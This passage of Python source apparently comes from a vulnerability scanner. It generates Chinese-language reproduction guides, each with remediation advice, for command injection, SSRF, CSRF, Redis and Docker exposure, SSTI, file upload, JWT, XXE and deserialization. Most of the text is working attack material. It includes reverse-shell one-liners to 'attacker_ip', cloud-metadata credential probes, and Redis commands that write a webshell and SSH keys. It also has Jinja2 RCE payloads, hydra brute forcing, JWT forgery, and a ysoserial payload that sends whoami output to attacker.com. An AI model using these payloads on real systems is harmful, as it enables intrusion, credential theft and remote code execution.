     → {url};bash -i >& /dev/tcp/attacker_ip/4444 0>&1

     → {url};nc -e /bin/bash attacker_ip 4444



  5. 【curl测试】

     $ curl "{url};id"

     $ curl "{url}|whoami"



修复建议:

  ✓ 使用白名单验证命令参数

  ✓ 使用escapeshellarg/escapeshellcmd

  ✓ 禁止使用用户输入构造命令

  ✓ 最小化执行命令的权限

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── CSRF ─────

            elif "CSRF" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - Burp Suite

  - OWASP ZAP

  - 浏览器



复现步骤:

  1. 【识别CSRF漏洞】

     → 分析表单是否缺少CSRF token

     → 检查Cookie的SameSite属性



  2. 【构造攻击页面】

     → 创建HTML页面包含自动提交表单

     → 诱骗受害者访问



  3. 【攻击POC示例】

     <html><body>

     <form action="{url}" method="POST">

       <input type="hidden" name="action" value="transfer">

       <input type="hidden" name="amount" value="10000">

     </form>

     <script>document.forms[0].submit();</script>

     </body></html>



  4. 【GET型CSRF】

     → <img src="{url}?action=transfer&amount=10000">



修复建议:

  ✓ 添加CSRF token到所有表单

  ✓ 验证Referer头

  ✓ 设置Cookie的SameSite=Strict属性

  ✓ 对敏感操作使用二次验证

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── SSRF ─────

            elif "SSRF" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl

  - Burp Suite

  - ffuf



复现步骤:

  1. 【基本SSRF测试】

     → {url}http://127.0.0.1

     → {url}http://localhost



  2. 【内网探测】

     → {url}http://10.0.0.1:80

     → {url}http://192.168.1.1:22



  3. 【云服务元数据】

     → AWS: {url}http://169.254.169.254/latest/meta-data/

     → GCP: {url}http://metadata.google.internal/computeMetadata/v1/

     → Azure: {url}http://169.254.169.254/metadata/instance?api-version=2020-09-01



  4. 【curl测试】

     $ curl "{url}http://127.0.0.1"

     $ curl "{url}http://169.254.169.254/latest/meta-data/"



修复建议:

  ✓ 使用白名单验证URL

  ✓ 禁止访问内网IP地址

  ✓ 禁用云服务元数据端点

  ✓ 使用DNS解析验证域名

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Unauthorized Access / Auth Bypass ─────

            elif "Unauthorized Access" in vtype or "Authentication Bypass" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl

  - Burp Suite

  - Postman



复现步骤:

  1. 【直接访问】

     $ curl -v "{url}"



  2. 【Header绕过测试】

     $ curl -H "X-Original-URL: /admin" "{url}"

     $ curl -H "X-Forwarded-For: 127.0.0.1" "{url}"

     $ curl -H "X-Real-IP: 127.0.0.1" "{url}"

     $ curl -H "X-Remote-User: admin" "{url}"

     $ curl -H "X-Custom-IP-Authorization: 127.0.0.1" "{url}"



  3. 【IP伪造绕过】

     $ curl -H "X-Originating-IP: 127.0.0.1" "{url}"

     $ curl -H "X-Client-IP: 127.0.0.1" "{url}"

     $ curl -H "Client-IP: 127.0.0.1" "{url}"



  4. 【Host头绕过】

     $ curl -H "Host: localhost" "{url}"

     $ curl -H "X-Forwarded-Host: localhost" "{url}"

     $ curl -H "X-HTTP-Host-Override: localhost" "{url}"



  5. 【Burp Suite自动化测试】

     → 使用Burp的AuthMatrix插件

     → 使用Burp的Autorize插件

     → 配置低权限用户进行水平/垂直越权测试



  6. 【Session固定测试】

     $ curl -c cookies.txt -b cookies.txt "{url}"



修复建议:

  ✓ 在后端验证用户权限，不要依赖前端隐藏

  ✓ 对所有敏感端点进行认证检查

  ✓ 使用Role-Based Access Control (RBAC)

  ✓ 验证Header不应该作为认证依据

  ✓ 实施最小权限原则

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Exposed Admin Panel ─────

            elif "Exposed Admin Panel" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - 浏览器

  - nmap

  - dirsearch / gobuster

  - 弱口令字典



复现步骤:

  1. 【直接访问后台】

     → 在浏览器中访问: {url}



  2. 【后台路径探测】

     $ gobuster dir -u "{url}" -w /usr/share/seclists/Discovery/Web-Content/common-api-endpoints-microsoft.txt



  3. 【常见后台路径扫描】

     $ nmap --script http-enum -p80,443 {self.domain}



  4. 【弱口令尝试】

     $ hydra -l admin -P /usr/share/wordlists/rockyou.txt {url} http-post-form "/login.php:username=^USER^&password=^PASS^:F=invalid"



  5. 【默认口令测试】

     → admin/admin, admin/123456, admin/password

     → root/root, administrator/admin

     → 尝试空密码



  6. 【Session劫持】

     → 检查是否存在会话固定漏洞

     → 尝试使用已知的session ID访问



修复建议:

  ✓ 修改默认后台路径

  ✓ 实施强密码策略

  ✓ 添加双因素认证(2FA)

  ✓ 限制后台访问IP范围

  ✓ 添加登录失败锁定机制

  ✓ 使用WAF保护后台路径

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Exposed Database Service ─────

            elif "Exposed Database" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - nmap

  - metasploit

  - 数据库客户端工具



复现步骤:

  1. 【端口确认】

     $ nmap -p {url.split(':')[-1] if ':' in url else '3306'} -sV {self.domain}



  2. 【Banner获取】

     $ nc -v {self.domain} {url.split(':')[-1] if ':' in url else '3306'}



  3. 【数据库连接尝试】

     # MySQL

     $ mysql -h {self.domain} -P {url.split(':')[-1] if ':' in url else '3306'} -u root -p



     # PostgreSQL

     $ psql -h {self.domain} -p {url.split(':')[-1] if ':' in url else '5432'} -U postgres



     # MongoDB

     $ mongo {self.domain}:{url.split(':')[-1] if ':' in url else '27017'}



     # Redis

     $ redis-cli -h {self.domain} -p {url.split(':')[-1] if ':' in url else '6379'}



  4. 【Metasploit扫描】

     $ msfconsole

     msf > use auxiliary/scanner/mysql/mysql_version

     msf > set RHOSTS {self.domain}

     msf > run



  5. 【弱口令爆破】

     $ hydra -l root -P passwords.txt {self.domain} mysql



修复建议:

  ✓ 禁止数据库端口暴露在公网

  ✓ 使用防火墙限制数据库访问IP

  ✓ 修改数据库默认端口

  ✓ 使用强密码和密钥认证

  ✓ 启用数据库SSL连接

  ✓ 实施VPN或堡垒机访问

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Unauthorized Database Access ─────
            elif "Unauthorized" in vtype and ("Redis" in vtype or "MongoDB" in vtype or "Elasticsearch" in vtype or "ZooKeeper" in vtype or "Docker" in vtype):

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - nc / netcat
  - redis-cli / mongosh / curl
  - Metasploit Framework
  - Nmap

复现步骤:

  1. 【端口确认与Banner获取】

     $ nc -v {self.domain} {url.split(':')[-1] if ':' in url else '6379'}
     $ nmap -p {url.split(':')[-1] if ':' in url else '6379'} -sV {self.domain}

  2. 【Redis未授权利用】

     # 连接测试
     $ redis-cli -h {self.domain} -p {url.split(':')[-1] if ':' in url else '6379'}
     > INFO
     > KEYS *
     > GET <key_name>

     # 写webshell
     > config set dir /var/www/html
     > config set dbfilename shell.php
     > set x "<?php phpinfo();?>"
     > save

     # 写ssh密钥登录
     > config set dir /root/.ssh
     > config set dbfilename authorized_keys
     > set x "\\n\\n<ssh-public-key>\\n\\n"
     > save

  3. 【MongoDB未授权利用】

     $ mongosh {url}
     > show dbs
     > use admin
     > db.system.users.find()

  4. 【Elasticsearch未授权利用】

     $ curl "{url}/_cat/indices?v
     $ curl "{url}/_search?q=*:*"
     $ curl "{url}/_nodes?pretty

  5. 【ZooKeeper未授权利用】

     $ echo "envi" | nc {self.domain} {url.split(':')[-1] if ':' in url else '2181'}
     $ echo "ls /" | nc {self.domain} {url.split(':')[-1] if ':' in url else '2181'}

  6. 【Docker API未授权利用】

     $ curl "{url}/version
     $ curl "{url}/containers/json"
     $ curl -X POST "{url}/containers/create" -d '{"Image":"alpine","Cmd":["id"]}'

修复建议:

  ✓ 禁止数据库/中间件端口暴露在公网
  ✓ 设置强密码认证（Redis requirepass
  ✓ 启用访问控制列表（ACL
  ✓ 绑定内网访问限制来源IP
  ✓ 使用SSH隧道/VPN访问
  ✓ 定期更新数据库版本
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── CORS Misconfiguration ─────
            elif "CORS" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl
  - Burp Suite
  - 浏览器开发者工具

复现步骤:

  1. 【基础CORS测试】

     $ curl -H "Origin: https://evil.com" -v "{url}" 2>&1 | grep -i "access-control"

  2. 【验证凭证传输】

     $ curl -H "Origin: https://evil.com" -H "Cookie: sessionid=test" -v "{url}" 2>&1 | grep -i "access-control-allow-credentials"

  3. 【跨域数据窃取POC】

     <!DOCTYPE html>
     <html>
     <head><title>CORS POC</title></head>
     <body>
     <script>
     var xhr = new XMLHttpRequest();
     xhr.open('GET', '{url}');
     xhr.withCredentials = true;
     xhr.onload = function() {{
         alert(xhr.responseText);
     }};
     xhr.send();
     </script>
     </body></html>

  4. 【常见CORS配置错误类型】

     → 通配符Origin: * + credentials: true（危险）
     → 反射Origin值（任意域）
     → 前缀匹配绕过
     → 后缀匹配绕过
     → null Origin绕过

修复建议:

  ✓ 严格定义允许的Origin白名单
  ✓ 禁止使用通配符 *
  ✓ 凭证传输时严格校验Origin
  ✓ 使用Vary: Origin头
  ✓ 实施CSRF Token防护

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── SSTI ─────
            elif "Template Injection" in vtype or "SSTI" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - Burp Suite
  - tplmap
  - curl
  - 浏览器

复现步骤:

  1. 【基础SSTI检测】

     → 测试payload: {{7*7}}
     → 如果返回49，则存在SSTI

  2. 【模板引擎识别】

     → Jinja2: {{config}} {{7*'7'}} -> 49
     → Twig: {{7*7}} -> 49
     → Freemarker: ${7*7} -> 49
     → Velocity: #set($x=7*7) $x
     → ERB: <%= 7*7 %>

  3. 【Jinja2 RCE】

     → 读文件: {{ ''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read() }}
     → 命令执行: {{ config.__class__.__init__.__globals__['os'].popen('id').read() }}

  4. 【tplmap自动化利用】

     $ python tplmap.py -u "{url}?name=test"
     $ python tplmap.py -u "{url}?name=test" --os-shell

修复建议:

  ✓ 不要信任用户输入
  ✓ 使用安全的模板引擎（
  ✓ 对用户输入进行编码
  ✓ 使用沙箱模式运行模板
  ✓ 定期更新模板引擎版本
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Access Control Bypass ─────
            elif "Access Control Bypass" in vtype or "Authentication Bypass" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - Burp Suite
  - curl
  - 浏览器开发者工具

复现步骤:

  1. 【Header绕过测试】

     # X-Original-URL绕过:
     $ curl -H "X-Original-URL: /admin" "{url}"
     
     # X-Forwarded-For绕过:
     $ curl -H "X-Forwarded-For: 127.0.0.1" "{url}"
     
     # X-Rewrite-URL绕过:
     $ curl -H "X-Rewrite-URL: /admin" "{url}"

  2. 【路径后缀绕过】

     # 添加斜杠: {url}/
     # 添加点: {url}/.
     # 添加分号: {url}/..;/
     # URL编码: {url}/%2e%2e/admin
     # 添加扩展名: {url}.json
     # 添加参数: {url}?debug=true

  3. 【HTTP方法绕过】

     $ curl -X POST "{url}"
     $ curl -X PUT "{url}"
     $ curl -X PATCH "{url}"
     $ curl -X HEAD "{url}"
     $ curl -X OPTIONS "{url}"

  4. 【URL编码绕过】

     # 双重编码: ..%252f..%252fadmin
     # UNC路径: \\..\\..\\admin
     # 特殊字符: %00截断

  5. 【协议切换绕过】

     → HTTP → HTTPS
     → 端口切换: 80 → 8080
     → IP访问 vs 域名访问

修复建议:

  ✓ 在中间件层统一鉴权
  ✓ 不要依赖前端隐藏敏感接口
  ✓ 使用统一的认证中间件
  ✓ 实施严格的白名单
  ✓ 定期进行权限测试
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Reverse Engineering / Source Code Leakage ─────

            elif "Source Code Leakage" in vtype or "Source Map" in vtype or "Binary File" in vtype or "Backup File" in vtype or "Hardcoded Secret" in vtype or "Debug Interface" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - GitDumper / git-dumper (Git仓库提取)

  - svn-extractor (SVN仓库提取)

  - sourcemapper (SourceMap还原)

  - jd-gui / JADX (Java反编译)

  - IDA Pro / Ghidra (二进制逆向)

  - curl / wget (文件下载)

  - ripgrep / grep (密钥搜索)

  - 浏览器开发者工具



复现步骤:

  1. 【直接访问泄露文件】

     → 浏览器访问: {url}

     → curl下载: curl -s "{url}" -o leaked_file



  2. 【Git仓库提取】(如.git/config泄露)

     $ git-dumper {url.rsplit('/', 1)[0] if '/' in url else url} ./repo_dump

     $ cd repo_dump && git log --oneline -10

     $ git show HEAD  # 查看最新提交内容



  3. 【SVN仓库提取】

     $ svn-extractor {url.rsplit('/', 1)[0] if '/' in url else url}

     # 或使用wget递归下载

     $ wget -r -np {url.rsplit('/', 1)[0] if '/' in url else url}



  4. 【SourceMap还原源码】

     $ npm install -g sourcemapper

     $ sourcemapper -u {url} -o ./reconstructed_source

     # 或手动解析: curl {url} | python -m json.tool | head -50



  5. 【二进制文件分析】(jar/war/class/apk)

     # JAR/WAR反编译

     $ jd-gui app.jar

     # 或命令行提取

     $ unzip app.jar -d jar_extracted

     $ find jar_extracted -name "*.class" | head -10



     # APK反编译

     $ apktool d app.apk -o apk_decompiled

     $ jadx -d apk_source app.apk



     # DLL/EXE分析

     $ strings app.dll | grep -iE "password|secret|key|token|api"

     $ ildasm app.dll /out=app.il



  6. 【备份文件内容查看】

     $ file leaked_file  # 判断文件类型

     $ strings leaked_file | grep -iE "password|secret|key|api|config"

     $ cat leaked_file | head -100



  7. 【调试接口信息提取】

     # Spring Boot Actuator

     $ curl -s "{url.rsplit('/', 1)[0] if '/' in url else url}/actuator/env" | python -m json.tool

     $ curl -s "{url.rsplit('/', 1)[0] if '/' in url else url}/actuator/heapdump" -o heapdump.hprof



     # PHPInfo

     $ curl -s "{url}" | grep -iE "document_root|system|extension|php.ini|configuration"



     # ELMAH / Trace

     $ curl -s "{url}" | grep -iE "error|exception|password|connectionstring"



  8. 【JS硬编码密钥提取】

     $ curl -s "{url}" | grep -oE "api[_-]?key[^\s"']{20,}"

     $ curl -s "{url}" | grep -oE "AKIA[0-9A-Z]{16}"

     $ curl -s "{url}" | grep -oE "AIza[0-9A-Za-z_-]{35}"

     $ curl -s "{url}" | grep -oE "sk_live_[0-9a-zA-Z]{24,}"



  9. 【环境变量文件分析】

     $ curl -s "{url}" | grep -v "^#" | grep -E "=.+"

     # 重点查找: DATABASE_URL, SECRET_KEY, API_KEY, PASSWORD, TOKEN



  10. 【配置文件敏感信息】

     $ curl -s "{url}" | grep -iE "password|secret|key|token|credential|auth"



修复建议:

  ✓ 删除或禁止访问 .git、.svn、.hg 目录

  ✓ 禁止生产环境输出 SourceMap 文件

  ✓ 删除所有备份文件、临时文件、开发配置文件

  ✓ 关闭调试模式，禁用 phpinfo、actuator 等调试接口

  ✓ 将敏感配置移出代码仓库，使用环境变量或密钥管理服务

  ✓ 前端代码中禁止硬编码 API Key、密钥、密码

  ✓ 使用 .gitignore 排除敏感文件

  ✓ 部署前清理开发依赖和配置文件

  ✓ 对二进制文件进行混淆/加固处理

  ✓ 配置Web服务器禁止访问敏感路径

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── Information Disclosure ─────

            elif "Information Disclosure" in vtype or "Stack Trace" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl

  - 浏览器开发者工具

  - Burp Suite



复现步骤:

  1. 【触发错误】

     → 访问不存在的页面: {url}/nonexistent

     → 发送非法参数: {url}?id=' OR 1=1--

     → 提交异常数据触发500错误



  2. 【提取信息】

     $ curl -s "{url}/nonexistent" | grep -E "(Error|Exception|Traceback|Warning)"



  3. 【路径泄露分析】

     $ curl -s "{url}?test=<script>" | grep -oE "/[a-zA-Z0-9_/\\-]+\\.[a-zA-Z]+"



  4. 【框架识别】

     → 查看错误页面中的技术栈信息

     → 提取版本号用于后续CVE搜索

     → 搜索框架已知漏洞



  5. 【Git信息探测】

     $ curl -s "{url}/.git/config"

     $ curl -s "{url}/.git/HEAD"

     $ curl -s "{url}/.svn/entries"



修复建议:

  ✓ 配置自定义错误页面

  ✓ 关闭调试模式（Django DEBUG=False等）

  ✓ 禁用详细的错误报告

  ✓ 日志记录到文件而非输出到前端

  ✓ 定期清理.git和.svn目录

  ✓ 使用WAF过滤敏感信息泄露

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── SSRF ─────

            elif "SSRF" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl / wget

  - Burp Suite (抓包修改)

  - gopherus (gopher协议利用)

  - SSRFmap (自动化SSRF利用)

  - cloud_meta_enum.py (云元数据枚举)



复现步骤:

  1. 【基础SSRF测试】

     → 访问: {url}

     → curl: curl -v "{url}"

     → 观察是否返回内网内容



  2. 【内网端口扫描】

     $ for port in 22 80 443 3306 6379 8080; do

       curl -s -o /dev/null -w "%{{http_code}}" "{url.split('?')[0]}?url=http://127.0.0.1:${{port}}"

     done



  3. 【云元数据获取】

     → AWS: {url.split('?')[0]}?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

     → GCP: {url.split('?')[0]}?url=http://metadata.google.internal/computeMetadata/v1/

     → Azure: {url.split('?')[0]}?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01



  4. 【协议利用】

     → dict协议: {url.split('?')[0]}?url=dict://127.0.0.1:6379/INFO

     → gopher协议: gopherus --upload-exploit redis

     → file协议: {url.split('?')[0]}?url=file:///etc/passwd



  5. 【盲SSRF检测】

     → 使用Burp Collaborator或DNSLog

     → {url.split('?')[0]}?url=http://your-dnslog-domain.com



修复建议:

  ✓ 实施URL白名单，只允许访问预定义域名

  ✓ 禁止内网IP访问(127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16)

  ✓ 禁用危险协议(dict, gopher, file, ftp)

  ✓ 对返回内容进行过滤，不直接展示原始响应

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── CSRF ─────

            elif "CSRF" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - 浏览器

  - Burp Suite (生成POC)

  - CSRFTester



复现步骤:

  1. 【确认无CSRF Token】

     → 访问: {url}

     → 查看表单中是否有 csrf_token / authenticity_token 等隐藏字段

     → 查看响应头中是否有 X-CSRF-Token



  2. 【构造CSRF POC】

     创建HTML文件:

     <html><body>

     <form action="{url}" method="POST">

       <input type="hidden" name="email" value="hacker@evil.com">

       <input type="hidden" name="password" value="hacked">

     </form>

     <script>document.forms[0].submit();</script>

     </body></html>



  3. 【利用流程】

     → 诱使已登录用户访问上述HTML页面

     → 浏览器自动发送带有用户Cookie的POST请求

     → 目标服务器执行状态变更操作



  4. 【GET型CSRF测试】

     → <img src="{url}?action=delete&id=1">

     → 嵌入论坛/邮件中诱使访问



修复建议:

  ✓ 所有状态变更操作使用POST/PUT/DELETE方法

  ✓ 实现CSRF Token(同步令牌模式)

  ✓ 验证Referer/Origin头

  ✓ 设置Cookie的SameSite属性为Strict或Lax

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── 文件上传 ─────

            elif "File Upload" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl (上传测试)

  - Burp Suite (修改请求)

  - Weevely (生成PHP WebShell)

  - 蚁剑/冰蝎 (WebShell管理)



复现步骤:

  1. 【基础上传测试】

     $ curl -X POST -F "file=@shell.php" "{url}"

     → 观察响应中是否包含上传成功路径



  2. 【WebShell上传】

     $ weevely generate password shell.php

     $ curl -X POST -F "file=@shell.php" "{url}"

     → 获取上传路径后连接: weevely http://target/uploads/shell.php password



  3. 【绕过技巧】

     → 双扩展名: shell.php.jpg

     → 空字节: shell.php%00.jpg

     → 大小写: shell.PhP

     → Content-Type修改: image/jpeg

     → .htaccess上传: AddType application/x-httpd-php .jpg



  4. 【路径遍历上传】

     $ curl -X POST -F "file=@shell.php;filename=../../shell.php" "{url}"



  5. 【图片马制作】

     $ copy /b normal.jpg + shell.php shell.jpg  (Windows)

     $ cat normal.jpg shell.php > shell.jpg  (Linux)



修复建议:

  ✓ 白名单验证文件扩展名

  ✓ 验证文件内容(Magic Number)

  ✓ 重命名上传文件

  ✓ 存储到非Web根目录

  ✓ 禁止上传目录执行PHP

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── 逻辑漏洞 ─────

            elif "Logic" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - Burp Suite (抓包改包)

  - 浏览器开发者工具

  - curl



复现步骤:

  1. 【IDOR越权测试】

     → 访问: {url}

     → 修改URL中的ID参数: /api/user/1 → /api/user/2

     → 对比不同ID返回的数据

     $ curl -H "Cookie: session=your_session" "{url}"

     $ curl -H "Cookie: session=your_session" "{url.replace('/1', '/2')}"



  2. 【密码重置逻辑】

     → 修改重置邮箱为自己的邮箱

     → 修改token为任意值或空值

     → 参数污染: email=victim@mail.com&email=hacker@mail.com



  3. 【支付逻辑】

     → 修改金额为0或负数

     → 修改数量为负数

     → 修改折扣为100%

     $ curl -X POST -d '{{"amount":0}}' -H "Content-Type: application/json" "{url}"



  4. 【权限提升】

     → 修改role参数: role=user → role=admin

     → 添加is_admin参数: is_admin=true

     → 修改HTTP方法: GET → PUT/PATCH



修复建议:

  ✓ 实施基于会话的权限验证

  ✓ 使用不可预测的UUID代替自增ID

  ✓ 服务端验证所有敏感操作

  ✓ 关键操作需要二次验证

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── JWT ─────

            elif "JWT" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - jwt_tool (JWT分析利用)

  - jwt.io (在线解码)

  - Burp Suite JWT Plugin

  - hashcat (密钥爆破)



复现步骤:

  1. 【获取JWT Token】

     → 登录目标网站

     → 从Cookie/Authorization头/响应体中提取JWT

     → 在 jwt.io 上解码查看Header和Payload



  2. 【None算法绕过】

     $ python3 jwt_tool.py <JWT_TOKEN> -X a

     → 将算法改为none，移除签名

     → 使用生成的token访问: curl -H "Authorization: Bearer <FORGED_TOKEN>" "{url}"



  3. 【弱密钥爆破】

     $ hashcat -a 0 -m 16500 <JWT_TOKEN> rockyou.txt

     $ python3 jwt_tool.py <JWT_TOKEN> -C -d rockyou.txt

     → 获取密钥后用密钥签名任意payload



  4. 【RS256转HS256混淆】

     $ python3 jwt_tool.py <JWT_TOKEN> -X k -pk public_key.pem

     → 用公钥作为HMAC密钥签名



  5. 【Payload篡改】

     $ python3 jwt_tool.py <JWT_TOKEN> -T

     → 修改role为admin

     → 修改user_id为目标用户

     → 重新签名



修复建议:

  ✓ 禁止none算法

  ✓ 使用强随机密钥(至少256位)

  ✓ RS256和HS256不共用密钥

  ✓ 设置token过期时间(exp)

  ✓ 验证issuer和audience

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── API安全 ─────

            elif "API" in vtype and ("Mass Assignment" in vtype or "Rate Limit" in vtype or "GraphQL" in vtype or "Info Leak" in vtype):

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - curl / Postman

  - Burp Suite

  - GraphQL Voyager (Schema可视化)

  - Kiterunner (API端点发现)



复现步骤:

  1. 【批量赋值测试】

     $ curl -X PUT -H "Content-Type: application/json" \\

       -d '{{"role":"admin","is_admin":true}}' \\

       -H "Authorization: Bearer <TOKEN>" "{url}"



  2. 【速率限制测试】

     $ for i in $(seq 1 100); do

       curl -s -o /dev/null -w "%{{http_code}}\\n" -X POST "{url}" -d '{{"user":"admin","pass":"wrong"}}'

     done

     → 观察是否返回429 Too Many Requests



  3. 【GraphQL内省】

     $ curl -X POST "{url}" \\

       -H "Content-Type: application/json" \\

       -d '{{"query":"{{__schema{{types{{name,fields{{name}}}}}}}}"}}'

     → 获取完整Schema后构造恶意查询



  4. 【API文档泄露】

     → 访问: {url}/swagger-ui.html

     → 访问: {url}/openapi.json

     → 访问: {url}/api-docs



  5. 【深度查询攻击】

     $ curl -X POST "{url}" \\

       -d '{{"query":"{{user{{friends{{friends{{email}}}}}}}}"}}'

     → 嵌套查询导致DoS



修复建议:

  ✓ 白名单允许的字段

  ✓ 实施API速率限制

  ✓ 生产环境关闭GraphQL内省

  ✓ 关闭API文档公开访问

  ✓ 限制查询深度和复杂度

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── XXE ─────

            elif "XXE" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - XXExploiter (XXE利用工具)

  - Burp Suite Collaborator

  - interactsh (带外交互检测)

  - curl



复现步骤:

  1. 【识别XML端点】

     $ curl -X POST "{url}" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><foo/>'

     → 观察响应是否解析XML



  2. 【基础XXE-文件读取】

     $ curl -X POST "{url}" \\
       -H "Content-Type: application/xml" \\
       -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'

     → 检查响应中是否包含文件内容



  3. 【带外交互XXE】

     $ interactsh-client

     → 获取子域名: xxx.oast.fun

     $ curl -X POST "{url}" \\
       -H "Content-Type: application/xml" \\
       -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://xxx.oast.fun/evil.dtd">%xxe;]><foo/>'

     → 观察interactsh是否收到DNS/HTTP请求



  4. 【Blind XXE - 数据外带】

     → 构造恶意DTD文件托管在攻击者服务器

     → 通过外部实体+参数实体组合外带文件内容



  5. 【XXE-SSRF组合利用】

     $ curl -X POST "{url}" \\
       -H "Content-Type: application/xml" \\
       -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>'

     → 利用XXE进行SSRF攻击内网



修复建议:

  ✓ 禁用外部实体解析(DTD、外部参数实体)

  ✓ 使用安全的XML解析器配置

  ✓ Java: DocumentBuilderFactory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)

  ✓ Python: 禁用lxml的entity加载, 使用defusedxml

  ✓ 输入校验,过滤<!DOCTYPE>和<!ENTITY>

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""

            # ───── 反序列化 ─────

            elif "反序列化" in vtype:

                step += f"""

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

工具准备:

  - ysoserial (Java反序列化payload生成)

  - marshalsec (Java反序列化利用)

  - pickle9 (Python pickle利用)

  - Burp Suite

  - nc (netcat)



复现步骤:

  1. 【识别反序列化端点】

     $ curl -v "{url}"

     → 检查响应头Content-Type是否为application/octet-stream

     → 检查端点是否接受序列化数据



  2. 【Java反序列化利用(ysoserial)】

     $ java -jar ysoserial.jar CommonsCollections1 'curl http://attacker.com/`whoami`' > payload.bin

     $ curl -X POST "{url}" \\
       -H "Content-Type: application/octet-stream" \\
       --data-binary @payload.bin

     → 在attacker.com监听: nc -lvnp 80

     → 观察是否收到命令执行结果



  3. 【JBoss/WildFly特定利用】

     $ curl http://{url}/invoker/JMXInvokerServlet --output -

     → 检查是否返回Java序列化数据

     $ java -jar ysoserial.jar JBossInterceptors1 'command' > p.bin

     $ curl -X POST "http://{url}/invoker/JMXInvokerServlet" --data-binary @p.bin



  4. 【Python Pickle利用】

     → 构造恶意pickle payload

